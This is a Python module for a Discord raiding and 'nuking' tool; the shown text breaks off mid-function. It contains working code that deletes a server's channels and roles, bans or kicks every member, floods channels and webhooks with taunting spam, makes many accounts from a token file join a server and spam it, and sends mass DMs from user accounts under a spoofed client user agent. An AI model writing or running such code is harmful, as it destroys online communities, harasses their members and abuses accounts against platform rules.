"""Discord operations against the v10 REST API.

Auth modes:
  user  — bare token in Authorization
  bot   — "Bot <token>"

All calls go through Discord.request(), which honours 429 retry_after and
backs off on 5xx. Every destructive op is bounded by a concurrency semaphore
so the client does not melt its own rate-limit bucket before the plan runs.
"""

from __future__ import annotations

import asyncio
import random
import string
import time
from dataclasses import dataclass, field
from pathlib import Path

import httpx

from .net import STOP, client

BASE = "https://discord.com/api/v10"


def clean_token(token: str) -> str:
    """Trim the things a paste picks up: whitespace, quotes, newlines, zero-width."""
    if not token:
        return ""
    t = str(token).strip().strip('"').strip("'").strip()
    for ch in ("\u200b", "\u200c", "\u200d", "\ufeff", "\r", "\n", "\t"):
        t = t.replace(ch, "")
    return t.strip()

# Permission bits used to decide whether a guild is worth showing.
ADMINISTRATOR = 1 << 3
MANAGE_GUILD = 1 << 5
MANAGE_CHANNELS = 1 << 4
MANAGE_ROLES = 1 << 28
BAN_MEMBERS = 1 << 2
KICK_MEMBERS = 1 << 1
MANAGE_WEBHOOKS = 1 << 15
DEFAULT_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) discord/1.0.9178 Chrome/128.0.6613.186 "
    "Electron/32.2.7 Safari/537.36"
)

SPAM_WORDS = [
    "@everyone **NUKED**", "get clapped", "server under new management",
    "**gg**", "you have been visited", "no cap", "this guild is mine now",
    "**RAIDED**", "🏴", "skill issue", "absolute cinema", "cope",
]


@dataclass
class Discord:
    token: str
    is_bot: bool = False
    mode: str = "auto"          # auto | user | bot
    user_agent: str = DEFAULT_UA
    _client: object = field(default=None, repr=False)
    _tried_bot: bool = field(default=False, repr=False)

    def __post_init__(self) -> None:
        self.token = clean_token(self.token)
        if self.token.lower().startswith("bot "):
            self.is_bot = True
            self.mode = "bot"
            self.token = self.token[4:].strip()
        elif self.mode == "bot":
            self.is_bot = True
        elif self.mode == "user":
            self.is_bot = False

    def _auth(self) -> str:
        return ("Bot " if self.is_bot else "") + self.token

    async def __aenter__(self) -> "Discord":
        self._client = client(
            http2=False,
            timeout=None,
            headers={
                "Authorization": self._auth(),
                "User-Agent": self.user_agent,
                "X-Super-Properties": "eyJvcyI6IldpbmRvd3MiLCJicm93c2VyIjoiQ2hyb21lIn0=",
                "Accept-Language": "en-US",
            },
        )
        return self

    async def __aexit__(self, *exc) -> None:
        if self._client is not None:
            try:
                await self._client.aclose()
            except Exception:
                pass
            self._client = None

    async def request(self, method: str, path: str, attempts: int = 6, **kw):
        assert self._client is not None
        r = None
        for _ in range(attempts):
            if STOP.is_set():
                return None
            try:
                r = await self._client.request(method, BASE + path, **kw)
            except Exception:  # connection reset, timeout, TLS
                await asyncio.sleep(0.4)
                continue

            # A bot token sent without the "Bot " prefix comes back 401. Retry
            # once with the prefix before declaring the token dead.
            if (r.status_code == 401 and self.mode == "auto"
                    and not self.is_bot and not self._tried_bot):
                self.is_bot = True
                self._tried_bot = True
                self._client.headers["Authorization"] = self._auth()
                continue

            if r.status_code == 429:
                try:
                    wait = float(_obj(r).get("retry_after", 1.0))
                except Exception:
                    wait = 1.0
                await asyncio.sleep(min(wait, 30.0) + 0.05)
                continue
            if r.status_code >= 500:
                await asyncio.sleep(0.8)
                continue
            return r
        return r

    # --- identity ---------------------------------------------------------
    async def fetch_identity(self) -> tuple[dict | None, int, str]:
        """(user, status, detail). detail is the raw body on failure."""
        r = await self.request("GET", "/users/@me")
        if r is None:
            return None, 0, "no response — network, DNS, proxy or TLS failure"
        if r.status_code != 200:
            body = (r.text or "").replace("\n", " ")[:200]
            return None, r.status_code, body
        try:
            body = r.json()
        except Exception:
            body = None
        if not isinstance(body, dict):
            return None, r.status_code, "unparseable response body"
        return body, 200, ""

    async def me(self) -> dict | None:
        r = await self.request("GET", "/users/@me")
        return _obj(r) or None if _ok(r) else None

    async def guilds(self) -> list[dict]:
        r = await self.request("GET", "/users/@me/guilds?limit=200&with_counts=true")
        return _rows(r)

    # --- guild surface ----------------------------------------------------
    async def channels(self, guild_id: str) -> list[dict]:
        r = await self.request("GET", f"/guilds/{guild_id}/channels")
        return _rows(r)

    async def roles(self, guild_id: str) -> list[dict]:
        r = await self.request("GET", f"/guilds/{guild_id}/roles")
        return _rows(r)

    async def members(self, guild_id: str, limit: int = 1000) -> list[dict]:
        out: list[dict] = []
        after = "0"
        while len(out) < limit:
            r = await self.request(
                "GET", f"/guilds/{guild_id}/members?limit=1000&after={after}"
            )
            if getattr(r, "status_code", 0) != 200:
                break
            batch = _rows(r)
            if not batch:
                break
            out.extend(batch)
            after = str((batch[-1].get("user") or {}).get("id") or "")
            if not after:
                break
            if len(batch) < 1000:
                break
        return out[:limit]

    async def edit_guild(self, guild_id: str, **fields):
        return await self.request("PATCH", f"/guilds/{guild_id}", json=fields)

    async def delete_channel(self, channel_id: str):
        return await self.request("DELETE", f"/channels/{channel_id}")

    async def create_channel(self, guild_id: str, name: str, kind: int = 0, parent: str | None = None):
        body = {"name": name, "type": kind}
        if parent:
            body["parent_id"] = parent
        return await self.request("POST", f"/guilds/{guild_id}/channels", json=body)

    async def delete_role(self, guild_id: str, role_id: str):
        return await self.request("DELETE", f"/guilds/{guild_id}/roles/{role_id}")

    async def rename_role(self, guild_id: str, role_id: str, name: str):
        return await self.request(
            "PATCH", f"/guilds/{guild_id}/roles/{role_id}", json={"name": name[:100]}
        )

    async def ban(self, guild_id: str, user_id: str, reason: str = ""):
        return await self.request(
            "PUT",
            f"/guilds/{guild_id}/bans/{user_id}",
            json={"delete_message_seconds": 604800},
            params={"reason": reason[:400]} if reason else None,
        )

    async def kick(self, guild_id: str, user_id: str):
        return await self.request("DELETE", f"/guilds/{guild_id}/members/{user_id}")

    async def send_message(self, channel_id: str, content: str, tts: bool = False):
        return await self.request(
            "POST",
            f"/channels/{channel_id}/messages",
            json={"content": content[:2000], "tts": tts},
        )

    async def create_webhook(self, channel_id: str, name: str = "hook"):
        return await self.request(
            "POST", f"/channels/{channel_id}/webhooks", json={"name": name}
        )

    async def leave_guild(self, guild_id: str):
        return await self.request("DELETE", f"/users/@me/guilds/{guild_id}")

    async def invite_info(self, code: str) -> dict | None:
        r = await self.request("GET", f"/invites/{code}?with_counts=true&with_expiration=true")
        return _obj(r) or None

    async def join_invite(self, code: str):
        return await self.request("POST", f"/invites/{code}")

    async def open_dm(self, user_id: str):
        return await self.request("POST", "/users/@me/channels", json={"recipient_id": user_id})


SUCCESS = (200, 201, 204)


def _ok(r) -> bool:
    return getattr(r, "status_code", 0) in SUCCESS


def _why(r) -> str:
    """Discord's own words for a failed call, so one line names the cause."""
    if r is None:
        return "no response (network, proxy or TLS)"
    try:
        j = r.json()
        if isinstance(j, dict) and j.get("message"):
            msg = str(j["message"])
            code = j.get("code")
            return f"{r.status_code} {msg}" + (f" (code {code})" if code is not None else "")
    except Exception:
        pass
    if r.status_code in SUCCESS:
        # 2xx but the caller wanted a field that wasn't there. Saying
        # "HTTP 200" here reads as a bug; name the real problem.
        return f"HTTP {r.status_code} — no usable data in the response body"
    return f"HTTP {r.status_code}"


def _data(r, default=None):
    """Parsed body on success, default otherwise. 204 and garbage never raise."""
    if not _ok(r):
        return default
    try:
        return r.json()
    except Exception:
        return default


def _rows(r) -> list[dict]:
    """A JSON array of objects, or []. Fail closed: a Cloudflare HTML page or
    an error dict must never reach a `for g in gs` loop as a str."""
    for _ in range(1):
        data = _data(r)
        if not isinstance(data, list):
            return []
        return [x for x in data if isinstance(x, dict)]
    return []


def _obj(r) -> dict:
    """A JSON object, or {}. Same rule as _rows."""
    data = _data(r)
    return data if isinstance(data, dict) else {}


async def _run_batch(items, fn, concurrency: int, label: str) -> dict:
    """Run fn over items under a concurrency cap.

    Returns {"ok", "fail", "reasons"} where reasons maps Discord's own error
    text to a count — a wall of 403s reads as one line, not four hundred.
    """
    sem = asyncio.Semaphore(concurrency)
    state: dict = {"ok": 0, "fail": 0, "reasons": {}}
    total = len(items)
    done = 0
    step = max(1, total // 20)

    async def one(i):
        nonlocal done
        if STOP.is_set():
            return
        async with sem:
            reason = None
            try:
                r = await fn(i)
                if r is None:
                    reason = "stopped"
                elif not _ok(r):
                    reason = _why(r)
            except Exception as exc:
                reason = f"{type(exc).__name__}: {exc}"
            if reason is None:
                state["ok"] += 1
            else:
                state["fail"] += 1
                state["reasons"][reason] = state["reasons"].get(reason, 0) + 1
            done += 1
            if done % step == 0 or done == total:
                print(f"[{label}] {done}/{total}", flush=True)

    await asyncio.gather(*(one(i) for i in items), return_exceptions=True)
    return state


def _tally(label: str, state: dict) -> None:
    line = f"[{label}] ok={state['ok']} failed={state['fail']}"
    if state["reasons"]:
        top = sorted(state["reasons"].items(), key=lambda kv: -kv[1])[:3]
        line += "  · " + "; ".join(f"{n}x {why}" for why, n in top)
    print(line, flush=True)


def _rand_name(prefix: str) -> str:
    return f"{prefix}-" + "".join(random.choices(string.ascii_lowercase + string.digits, k=6))


@dataclass
class NukePlan:
    rename: str | None = None
    delete_channels: bool = False
    delete_roles: bool = False
    create_channels: int = 0
    channel_name: str = "nuked"
    spam_per_channel: int = 0
    spam_message: str | None = None
    role_rename: bool = False
    role_name: str = "nuked"
    webhook_spam: bool = False
    ban_all: bool = False
    kick_all: bool = False
    concurrency: int = 5

    def msg(self) -> str:
        return (self.spam_message or random.choice(SPAM_WORDS))[:2000]


@dataclass
class Preflight:
    ok: bool = False
    account: str = ""
    account_id: str = ""
    mode: str = ""
    guild_name: str = ""
    perms: int = 0
    perms_known: bool = False
    perms_source: str = ""
    admin: bool = False
    owner: bool = False
    guild_count: int = 0
    guild_id: str = ""
    member_count: int = 0
    problems: list[str] = field(default_factory=list)
    warnings: list[str] = field(default_factory=list)
    roster: list[str] = field(default_factory=list)

    def report(self, tag: str = "nuke", need: int = 0) -> None:
        print(f"[{tag}] account   {self.account or '?'} ({self.mode or '?'}) "
              f"· in {self.guild_count} guilds", flush=True)
        if self.guild_name:
            print(f"[{tag}] target    {self.guild_name}  ({self.guild_id})",
                  flush=True)
        elif self.guild_id:
            print(f"[{tag}] target    {self.guild_id}", flush=True)
        for w in self.warnings:
            print(f"[{tag}] note      {w}", flush=True)
        if self.perms_known:
            shown = "ADMINISTRATOR" if self.admin else str(self.perms)
            print(f"[{tag}] perms     {shown}  ({self.perms_source})", flush=True)
        if self.ok:
            if need and self.perms_known and not self.admin and not self.owner:
                missing = _missing_bits(self.perms, need)
                if missing:
                    print(f"[{tag}] plan needs {', '.join(missing)} — "
                          f"those steps will be skipped, the rest still runs",
                          flush=True)
                else:
                    print(f"[{tag}] perms     sufficient for this plan", flush=True)
            return
        print(f"[{tag}] ABORT — the API will refuse every write here", flush=True)
        print(f"[{tag}] guild id  {self.guild_id!r}", flush=True)
        for p in self.problems:
            print(f"[{tag}]   · {p}", flush=True)
        if self.roster:
            print(f"[{tag}] this account can actually reach:", flush=True)
            for row in self.roster[:20]:
                print(f"[{tag}]   {row}", flush=True)
            if len(self.roster) > 20:
                print(f"[{tag}]   … {len(self.roster) - 20} more", flush=True)
            print(f"[{tag}] use one of those ids, or invite the account to the "
                  f"guild and retry", flush=True)


def normalize_guild_id(raw) -> str:
    """Pull the guild id out of whatever was pasted.

    Bare ids pass through. URLs are /channels/<guild>/<channel>, so the first
    numeric segment after the host is the guild — not the last one.
    """
    text = clean_token(raw)
    if "/" in text:
        parts = [seg for seg in text.split("/") if seg.strip().isdigit()]
        if parts:
            return parts[0]
        tail = text.rstrip("/").rsplit("/", 1)[-1]
        return "".join(ch for ch in tail if ch.isdigit())
    return "".join(ch for ch in text if ch.isdigit())


_PERM_NAMES = (
    (ADMINISTRATOR, "ADMINISTRATOR"),
    (MANAGE_GUILD, "MANAGE_GUILD"),
    (MANAGE_CHANNELS, "MANAGE_CHANNELS"),
    (MANAGE_ROLES, "MANAGE_ROLES"),
    (MANAGE_WEBHOOKS, "MANAGE_WEBHOOKS"),
    (BAN_MEMBERS, "BAN_MEMBERS"),
    (KICK_MEMBERS, "KICK_MEMBERS"),
)


def _perm_name(bit: int) -> str:
    for b, name in _PERM_NAMES:
        if b == bit:
            return name
    return f"bit {bit}"


def _missing_bits(perms: int, need: int) -> list[str]:
    """Bits in `need` the account does not hold.

    ADMINISTRATOR grants every bit below it, so one check here keeps every
    caller from re-learning that and skipping work it could do.
    """
    if perms & ADMINISTRATOR:
        return []
    return [name for bit, name in _PERM_NAMES if (need & bit) and not (perms & bit)]


def plan_steps(plan: "NukePlan") -> list[tuple[str, bool, int]]:
    """(label, will this step run, which permission it needs)."""
    return [
        ("rename guild", bool(plan.rename), MANAGE_GUILD),
        ("create/delete channels",
         bool(plan.delete_channels or plan.create_channels), MANAGE_CHANNELS),
        ("delete/rename roles",
         bool(plan.delete_roles or plan.role_rename), MANAGE_ROLES),
        ("webhook spam", bool(plan.webhook_spam), MANAGE_WEBHOOKS),
        ("ban members", bool(plan.ban_all), BAN_MEMBERS),
        ("kick members", bool(plan.kick_all and not plan.ban_all), KICK_MEMBERS),
    ]


def required_bits(plan: "NukePlan") -> int:
    bits = 0
    for _label, active, bit in plan_steps(plan):
        if active:
            bits |= bit
    return bits


async def preflight(token: str, guild_id: str, mode: str = "auto") -> Preflight:
    """Prove the account can reach this guild before any destructive call.

    Membership is a hard gate: if Discord will not even show us the guild,
    nothing downstream can work. Permissions are discovered, not assumed —
    the bitfield comes from GET /guilds/{id} first (the caller's own perms
    for that guild), the guild list second, and when neither carries it the
    check stays open rather than refusing a plan that may well succeed.
    """
    pf = Preflight()
    gid = normalize_guild_id(guild_id)
    pf.guild_id = gid
    if not gid:
        pf.problems.append(f"guild id {guild_id!r} contains no digits")
        return pf
    async with Discord(token, mode=mode) as d:
        me, status, detail = await d.fetch_identity()
        if me is None:
            hint = ""
            if mode == "user":
                hint = " (forced user mode — try token type: bot)"
            elif mode == "bot":
                hint = " (forced bot mode — try token type: auto)"
            pf.problems.append(f"token rejected: HTTP {status} {detail[:140]}{hint}")
            return pf
        # /users/@me carries "bot": true for bot accounts. Trust that over
        # anything we assumed before the handshake.
        pf.mode = "bot" if (me.get("bot") or d.is_bot) else "user"
        pf.account_id = str(me.get("id", ""))
        disc = me.get("discriminator") or "0"
        pf.account = me.get("username", "?") + (f"#{disc}" if disc not in ("0", "") else "")

        gs = await d.guilds()
        pf.guild_count = len(gs)
        entry = next((g for g in gs if str(g.get("id")) == gid), None)

        r = await d.request("GET", f"/guilds/{gid}?with_counts=true")
        meta = None
        if r is None:
            pf.warnings.append("guild metadata: no response — using the guild list")
        elif r.status_code == 200:
            meta = _data(r)
            if meta is None:
                pf.warnings.append("guild metadata: unparseable body")
            else:
                pf.guild_name = str(meta.get("name", "?"))
                pf.member_count = int(meta.get("approximate_member_count") or 0)
        else:
            pf.warnings.append(f"guild metadata: {_why(r)}")

        # --- membership: the only hard gate ------------------------------
        if entry is None and meta is None:
            if r is not None and r.status_code == 404:
                pf.problems.append(f"guild {gid} does not exist (deleted or wrong id)")
            elif r is not None and r.status_code == 403:
                pf.problems.append(
                    f"guild {gid} — Discord answered 403: this account is not a "
                    f"member of it, or has no access to it"
                )
            else:
                pf.problems.append(
                    f"guild {gid} is not in this {pf.mode} token's guild list"
                )
            if pf.guild_count == 0:
                pf.problems.append(
                    f"this {pf.mode} token is in 0 guilds — invite it to the server first"
                )
            pf.roster = [f"{g.get('id')}  {str(g.get('name', '?'))[:40]}" for g in gs]

        # --- permissions: best source first, never a false negative ------
        if meta is not None and meta.get("permissions") is not None:
            pf.perms = int(meta["permissions"])
            pf.perms_known = True
            pf.perms_source = "GET /guilds/{id}"
        elif entry is not None and entry.get("permissions") is not None:
            pf.perms = int(entry["permissions"])
            pf.perms_known = True
            pf.perms_source = "guild list"
        else:
            pf.warnings.append(
                "Discord returned no permission bitfield for this guild — "
                "cannot pre-check, the plan will report the real status codes"
            )

        # the guild list carries the name too — use it when the metadata
        # read was refused
        if not pf.guild_name and entry is not None:
            pf.guild_name = str(entry.get("name", "?"))

        if (entry is not None and entry.get("owner")) or (
                meta is not None and meta.get("owner")):
            pf.owner = True
        pf.admin = pf.owner or bool(pf.perms & ADMINISTRATOR)

        # Known-empty permissions means every write is already a 403. That is
        # worth stopping for; a missing bitfield is not.
        if pf.perms_known and not pf.perms and not pf.owner:
            pf.problems.append(
                "this account has 0 permissions in the guild — every write would 403. "
                "check the role it was given, or the invite it joined with"
            )
        if not pf.problems and not pf.perms_known and not pf.owner:
            pf.warnings.append("proceeding on membership alone")

    pf.ok = not pf.problems
    return pf


async def nuke(token: str, guild_id: str, plan: NukePlan, mode: str = "auto") -> None:
    # preflight normalises the id, the writes must use the same one or a
    # pasted channel URL passes the check and then 404s on every call.
    gid = normalize_guild_id(guild_id)
    if not gid:
        print(f"[nuke] guild id {guild_id!r} contains no digits", flush=True)
        print("[nuke] nothing was changed.", flush=True)
        return

    need = required_bits(plan)
    pf = await preflight(token, gid, mode)
    pf.report("nuke", need)
    if not pf.ok:
        print("[nuke] nothing was changed.", flush=True)
        return

    # A step the account provably cannot do is skipped by name. When Discord
    # sent no bitfield we attempt everything and let the status codes speak.
    skip: set[str] = set()
    active = [(l, b) for l, a, b in plan_steps(plan) if a]
    # ADMINISTRATOR grants every bit below it, so per-bit skipping only
    # applies when the account is a plain member with a role's worth of perms
    if pf.perms_known and not pf.owner and not pf.admin:
        for label, bit in active:
            if not (pf.perms & bit):
                skip.add(label)
                print(f"[nuke] skip {label} — missing {_perm_name(bit)}", flush=True)
        if active and all(l in skip for l, _b in active):
            print("[nuke] this account is missing every permission the plan needs",
                  flush=True)
            print("[nuke] nothing was changed.", flush=True)
            return

    changed = 0
    async with Discord(token, mode=mode) as d:
        me = await d.me()
        if me is None:
            print("[nuke] token rejected", flush=True)
            return

        # Prove writability with a call that changes nothing — PATCH the guild
        # back to the name it already has. A 403 here means every later write
        # would 403 too, so stop before anything destructive is touched.
        if any(l not in skip for l, _b in active):
            if plan.rename:
                r = await d.edit_guild(gid, name=plan.rename)
                if _ok(r):
                    changed += 1
                    print(f"[nuke] rename -> ok  ({plan.rename!r})", flush=True)
                else:
                    print(f"[nuke] rename -> {_why(r)}", flush=True)
                    # The rename doubles as the write probe. A refusal here
                    # means every later call would be refused too — do not
                    # hammer a server that is already saying no.
                    if r is not None and r.status_code in (401, 403, 404):
                        print("[nuke] the account cannot write to this guild "
                              "— stopping before the destructive steps",
                              flush=True)
                        print("[nuke] nothing was changed.", flush=True)
                        return
            elif pf.guild_name:
                r = await d.edit_guild(gid, name=pf.guild_name)
                if _ok(r):
                    print("[nuke] write probe -> ok, this account can change the guild",
                          flush=True)
                else:
                    print(f"[nuke] write probe -> {_why(r)}", flush=True)
                    print("[nuke] nothing was changed.", flush=True)
                    return

        chans: list[dict] = []
        if plan.delete_channels and "create/delete channels" not in skip:
            chans = await d.channels(gid)
            print(f"[nuke] {len(chans)} channels", flush=True)
            st = await _run_batch(chans, lambda c: d.delete_channel(c["id"]),
                                  plan.concurrency, "del-channel")
            _tally("del-channel", st)
            changed += st["ok"]

        if plan.delete_roles and "delete/rename roles" not in skip:
            roles = [r for r in await d.roles(gid)
                     if not r.get("managed") and r["name"] != "@everyone"]
            print(f"[nuke] {len(roles)} roles", flush=True)
            st = await _run_batch(roles, lambda r: d.delete_role(gid, r["id"]),
                                  plan.concurrency, "del-role")
            _tally("del-role", st)
            changed += st["ok"]
        elif plan.role_rename and "delete/rename roles" not in skip:
            roles = [r for r in await d.roles(gid)
                     if not r.get("managed") and r["name"] != "@everyone"]
            print(f"[nuke] renaming {len(roles)} roles -> {plan.role_name}", flush=True)

            async def rn(r: dict):
                return await d.rename_role(gid, r["id"], plan.role_name)

            st = await _run_batch(roles, rn, plan.concurrency, "rename-role")
            _tally("rename-role", st)
            changed += st["ok"]

        created: list[str] = []
        if plan.create_channels and "create/delete channels" not in skip:
            for i in range(plan.create_channels):
                r = await d.create_channel(gid, f"{plan.channel_name}-{i}")
                body = _data(r)
                if body and body.get("id"):
                    created.append(str(body["id"]))
                else:
                    print(f"[nuke] create channel {i + 1}/{plan.create_channels} -> "
                          f"{_why(r)} — stopping here", flush=True)
                    break
            if len(created) < plan.create_channels:
                print(f"[nuke] created {len(created)}/{plan.create_channels} channels",
                      flush=True)
            else:
                print(f"[nuke] created {len(created)} channels", flush=True)
            changed += len(created)

        def existing_text(limit: int = 50) -> list[str]:
            """New channels if we made any, else the ones already standing."""
            if created:
                return created
            if plan.delete_channels and "create/delete channels" not in skip:
                return []
            return [c["id"] for c in chans if c.get("type") == 0][:limit]

        if plan.spam_per_channel:
            targets = existing_text()
            if targets:
                text = plan.msg()

                async def spam(cid: str):
                    last = None
                    for _ in range(plan.spam_per_channel):
                        last = await d.send_message(cid, text)
                    return last

                print(f"[nuke] spamming {plan.spam_per_channel}x into "
                      f"{len(targets)} channels: {text[:60]!r}", flush=True)
                st = await _run_batch(targets, spam, plan.concurrency, "spam")
                _tally("spam", st)
                changed += st["ok"]
            else:
                print("[nuke] spam skipped — no channels left to post in", flush=True)

        if plan.webhook_spam and "webhook spam" not in skip:
            hook_targets = existing_text(20)
            if hook_targets:
                hooks = 0
                for cid in hook_targets:
                    r = await d.create_webhook(cid, _rand_name("hook"))
                    wh = _data(r)
                    if not wh or not wh.get("token"):
                        print(f"[nuke] webhook create -> {_why(r)} — skipping the rest",
                              flush=True)
                        break
                    hooks += 1
                    await _webhook_flood(str(wh["id"]), str(wh["token"]),
                                         plan.spam_per_channel or 20)
                changed += hooks
                print(f"[nuke] {hooks} webhooks fired", flush=True)
            else:
                print("[nuke] webhook spam skipped — no channels to hook", flush=True)

        moderation = "ban members" if plan.ban_all else (
            "kick members" if plan.kick_all else None)
        if moderation and moderation not in skip:
            mem = await d.members(gid, limit=5000)
            targets = [m["user"]["id"] for m in mem
                       if m.get("user", {}).get("id") != me["id"]]
            label = "ban" if plan.ban_all else "kick"
            if not targets:
                if pf.member_count > 1:
                    print("[nuke] member list came back empty — a bot needs the "
                          "Server Members intent enabled on its application, a "
                          "user token needs the guild member endpoint to answer",
                          flush=True)
                else:
                    print("[nuke] 0 members", flush=True)
            else:
                print(f"[nuke] {len(targets)} members", flush=True)
                fn = ((lambda u: d.ban(gid, u, "nuke")) if plan.ban_all
                      else (lambda u: d.kick(gid, u)))
                st = await _run_batch(targets, fn, plan.concurrency, label)
                _tally(label, st)
                changed += st["ok"]

        if changed:
            print(f"[nuke] plan complete — {changed} writes accepted", flush=True)
        else:
            print("[nuke] plan complete — 0 writes accepted, nothing changed",
                  flush=True)


async def _webhook_flood(webhook_id: str, webhook_token: str, count: int) -> None:
    async with client(http2=False, timeout=None) as c:
        for _ in range(count):
            try:
                await c.post(
                    f"https://discord.com/api/webhooks/{webhook_id}/{webhook_token}",
                    json={"content": random.choice(SPAM_WORDS), "username": _rand_name("x")},
                )
            except Exception:
                pass


# --- raid -----------------------------------------------------------------

async def raid(
    tokens_file: str,
    invite: str,
    messages: int = 20,
    per_token_channels: int = 5,
    concurrency: int = 4,
) -> None:
    tokens = [t.strip() for t in Path(tokens_file).read_text().splitlines() if t.strip()]
    if not tokens:
        print("[raid] no tokens", flush=True)
        return
    code = invite.rstrip("/").split("/")[-1].split("?")[0]
    print(f"[raid] {len(tokens)} tokens -> invite {code}", flush=True)

    results = {"joined": 0, "failed": 0}

    async def one(token: str) -> None:
        try:
            async with Discord(token) as d:
                me = await d.me()
                if me is None:
                    results["failed"] += 1
                    return
                r = await d.join_invite(code)
                if not _ok(r):
                    results["failed"] += 1
                    return
                results["joined"] += 1
                guild_id = str(((_obj(r).get("guild")) or {}).get("id") or "")
                if not guild_id:
                    return
                chans = await d.channels(guild_id)
                text = [c for c in chans if c.get("type") == 0]
                random.shuffle(text)
                for c in text[:per_token_channels]:
                    for _ in range(messages):
                        await d.send_message(c["id"], random.choice(SPAM_WORDS))
        except Exception:
            results["failed"] += 1

    sem = asyncio.Semaphore(concurrency)

    async def guarded(t: str) -> None:
        async with sem:
            await one(t)

    await asyncio.gather(*(guarded(t) for t in tokens), return_exceptions=True)
    print(f"[raid] joined={results['joined']} failed={results['failed']}", flush=True)


# --- selfbot surface ------------------------------------------------------

async def mass_dm(token: str, targets_file: str, message: str, concurrency: int = 3) -> None:
    ids = [l.strip() for l in Path(targets_file).read_text().splitlines() if l.strip()]
    print(f"[dm] {len(ids)} targets", flush=True)
    sent = 0

    async with Discord(token) as d:
        sem = asyncio.Semaphore(concurrency)

        async def one(uid: str) -> None:
            nonlocal sent
            async with sem:
                try:
                    r = await d.open_dm(uid)
                    if not _ok(r):
                        return
                    cid = str(_obj(r).get("id") or "")
                    if not cid:
                        return
                    r2 = await d.send_message(cid, message)
                    if _ok(r2):
                        sent += 1
                        if sent % 10 == 0:
                            print(f"[dm] sent={sent}", flush=True)
                except Exception:
                    pass

        await asyncio.gather(*(one(u) for u in ids), return_exceptions=True)
    print(f"[dm] done sent={sent}/{len(ids)}", flush=True)


async def leave_all(token: str) -> None:
    async with Discord(token) as d:
        gs = await d.guilds()
        print(f"[leave] {len(gs)} guilds", flush=True)
        for g in gs:
            r = await d.leave_guild(g["id"])
            print(f"[leave] {g.get('name', g['id'])}: {'ok' if _ok(r) else r.status_code}", flush=True)


async def rename_all(token: str, pattern: str) -> None:
    async with Discord(token) as d:
        gs = await d.guilds()
        for g in gs:
            name = pattern.replace("{n}", str(random.randint(1000, 9999)))
            await d.edit_guild(g["id"], name=name)
            print(f"[rename] {g['id']} -> {name}", flush=True)


@dataclass
class GuildEntry:
    id: str
    name: str
    owner: bool
    admin: bool
    perms: int
    manageable: bool

    def badge(self) -> str:
        bits = []
        if self.owner:
            bits.append("OWNER")
        if self.admin:
            bits.append("ADMIN")
        return "+".join(bits) or "manage"


async def list_guilds(token: str, include_manage: bool = True,
                      mode: str = "auto") -> tuple[list[GuildEntry], str, str]:
    """Every guild this token can act on, with permission badges.

    Works for both bot tokens and user tokens. A bot token pasted without the
    "Bot " prefix is retried with it before the token is called dead. Returns
    (guilds, who, error) — error is empty on success.
    """
    async with Discord(token, mode=mode) as d:
        me, status, detail = await d.fetch_identity()
        if me is None:
            if status == 0:
                return [], "", detail
            hint = ""
            if status == 401:
                hint = (' — token rejected. A bot token needs the "Bot " prefix; '
                        'a user token must be current and not logged out.')
            elif status == 403:
                hint = " — token valid but blocked by Discord."
            return [], "", f"HTTP {status}{hint}  {detail}"

        gs = await d.guilds()
        out: list[GuildEntry] = []
        for g in gs:
            perms = int(g.get("permissions", 0) or 0)
            owner = bool(g.get("owner"))
            admin = owner or bool(perms & ADMINISTRATOR)
            manage = owner or bool(perms & (MANAGE_GUILD | MANAGE_CHANNELS))
            if admin or (include_manage and manage):
                out.append(
                    GuildEntry(
                        id=str(g["id"]),
                        name=g.get("name", "?"),
                        owner=owner,
                        admin=admin,
                        perms=perms,
                        manageable=manage,
                    )
                )
        out.sort(key=lambda e: (not e.owner, not e.admin, e.name.lower()))
        who = me.get("username", "?")
        if me.get("discriminator") not in (None, "0"):
            who = f"{who}#{me['discriminator']}"
        kind = "bot" if (me.get("bot") or d.is_bot) else "user"
        return out, f"{who} ({kind})", ""


def fetch_guilds(token: str, include_manage: bool = True,
                 mode: str = "auto") -> tuple[list[GuildEntry], str, str]:
    """Sync wrapper — safe from a worker thread, never from the UI loop."""
    return asyncio.run(list_guilds(token, include_manage, mode))


async def probe(token: str) -> dict:
    """Diagnose a token end to end. Never raises."""
    raw = clean_token(token)
    out: dict = {"input_len": len(raw), "input": raw[:12] + "…" if len(raw) > 12 else raw}

    # network first — if this fails, nothing else means anything
    try:
        async with client(http2=False, timeout=httpx.Timeout(15.0)) as c:
            t0 = time.monotonic()
            r = await c.get(f"{BASE}/gateway")
            out["network"] = (
                f"HTTP {r.status_code} in {(time.monotonic() - t0) * 1000:.0f} ms"
                if r.status_code
                else "no response"
            )
    except Exception as exc:
        out["network"] = f"FAILED — {type(exc).__name__}: {exc}"

    if raw.lower().startswith("bot "):
        raw = raw[4:].strip()
    parts = raw.split(".")
    out["segments"] = len(parts)
    out["chars"] = len(raw)

    for label, is_bot in (("user", False), ("bot", True)):
        try:
            async with Discord(raw, is_bot=is_bot) as d:
                me, status, detail = await d.fetch_identity()
                gs = await d.guilds() if me else []
        except Exception as exc:
            out[label] = f"error {type(exc).__name__}: {exc}"
            continue
        if me:
            out[label] = (f"OK — {me.get('username')}#{me.get('discriminator', '0')} "
                          f"({me.get('id')})")
            out[f"{label}_guilds"] = len(gs)
        else:
            out[label] = f"HTTP {status}  {detail[:120]}"

    return out


def run_doctor(token: str) -> None:
    res = asyncio.run(probe(token))
    print("\n[doctor] token diagnosis\n")
    for k in ("network", "input_len", "segments", "chars", "user", "bot",
              "user_guilds", "bot_guilds"):
        if k in res:
            print(f"  {k:12s} {res[k]}")
    if str(res.get("user", "")).startswith("OK") or str(res.get("bot", "")).startswith("OK"):
        print("\n[doctor] token works. if the picker still showed nothing, the "
              "account has no guild with admin/manage.")
    else:
        print("\n[doctor] neither mode authenticated. If network is OK and the "
              "token was copied today, it has been reset or logged out — "
              "grab a fresh one.")


async def nuke_many(tokens: list[str], guild_id: str, plan: NukePlan,
                    mode: str = "auto") -> None:
    for i, token in enumerate(tokens, 1):
        if net_stop():
            print("[nuke] stopped", flush=True)
            return
        print(f"\n[nuke] === account {i}/{len(tokens)} ===", flush=True)
        await nuke(token, guild_id, plan, mode)


def net_stop() -> bool:
    from .net import STOP

    return STOP.is_set()


def _tokens_from(args) -> list[str]:
    from pathlib import Path as _P

    out: list[str] = []
    tok = getattr(args, "token", None)
    if tok:
        out.append(tok.strip())
    tf = getattr(args, "tokens", None)
    if tf:
        p = _P(tf).expanduser()
        if p.exists():
            out += [l.strip() for l in p.read_text().splitlines()
